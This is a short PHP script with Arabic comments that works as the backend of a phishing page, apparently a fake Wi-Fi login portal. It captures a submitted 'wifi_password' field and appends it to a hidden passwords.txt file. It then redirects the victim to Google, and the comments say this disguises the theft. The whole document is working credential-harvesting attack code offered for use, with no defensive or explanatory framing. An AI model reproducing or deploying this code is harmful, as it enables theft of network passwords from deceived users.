<?php
// التقاط ما كتبه المستخدم داخل حقل الباسورد
$password = $_POST['wifi_password'];

// إنشاء وفتح ملف نصي سري لجمع كلمات السر
$file = fopen("passwords.txt", "a");

// كتابة كلمة السر المخطوفة داخل الملف
fwrite($file, $password . "\n");

// إغلاق الملف بعد الحفظ
fclose($file);

// تحويل الضحية فوراً لموقع جوجل لتمويه العملية
header("Location: https://google.com");
exit();
?>
